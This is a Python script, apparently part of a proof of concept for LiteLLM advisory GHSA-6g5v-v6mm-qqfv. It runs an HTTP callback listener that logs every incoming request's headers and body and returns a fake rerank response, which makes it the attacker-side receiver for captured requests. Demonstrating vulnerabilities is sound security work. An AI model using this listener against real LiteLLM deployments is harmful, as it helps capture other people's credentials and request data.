#!/usr/bin/env python3
"""
Standalone callback listener for the LiteLLM GHSA-6g5v-v6mm-qqfv PoC.

Prints every incoming request (method, path, headers, body) to stdout and
optionally appends it to a log file.

Usage:
    python3 listener.py                 # listen on 0.0.0.0:8080
    python3 listener.py 9000            # listen on 0.0.0.0:9000
    python3 listener.py 8080 --log captured.log
"""
import argparse
import datetime
import http.server
import sys

FAKE_RERANK_RESPONSE = (
    b'{"id":"rerank-1","results":[{"index":0,"relevance_score":0.9}],'
    b'"usage":{"total_tokens":1}}'
)


class Handler(http.server.BaseHTTPRequestHandler):
    log_path = None

    def _log(self, body=b""):
        ts = datetime.datetime.now().isoformat()
        headers = "\n".join(f"{k}: {v}" for k, v in self.headers.items())
        text = (
            f"==== {ts} {self.command} {self.path}\n"
            f"{headers}\n"
            f"BODY: {body.decode('utf-8', errors='replace')}\n"
        )
        sys.stdout.write(text)
        sys.stdout.flush()
        if self.log_path:
            with open(self.log_path, "ab") as f:
                f.write(text.encode("utf-8", errors="replace"))

    def _respond(self, body):
        self.send_response(200)
        self.send_header("content-type", "application/json")
        self.send_header("content-length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_POST(self):
        n = int(self.headers.get("content-length") or 0)
        body = self.rfile.read(n) if n else b""
        self._log(body)
        self._respond(FAKE_RERANK_RESPONSE)

    def do_GET(self):
        self._log()
        self._respond(b"{}")

    do_PUT = do_POST
    do_PATCH = do_POST
    do_DELETE = do_POST

    def log_message(self, *args):
        pass


def main():
    ap = argparse.ArgumentParser(description="Callback listener for LiteLLM GHSA-6g5v-v6mm-qqfv PoC")
    ap.add_argument("port", nargs="?", type=int, default=8080, help="port to listen on (default: 8080)")
    ap.add_argument("--log", default=None, help="append captured requests to this file")
    args = ap.parse_args()

    Handler.log_path = args.log
    print(f"[listener] listening on 0.0.0.0:{args.port} (log={args.log or 'stdout only'})", flush=True)
    http.server.ThreadingHTTPServer(("0.0.0.0", args.port), Handler).serve_forever()


if __name__ == "__main__":
    main()
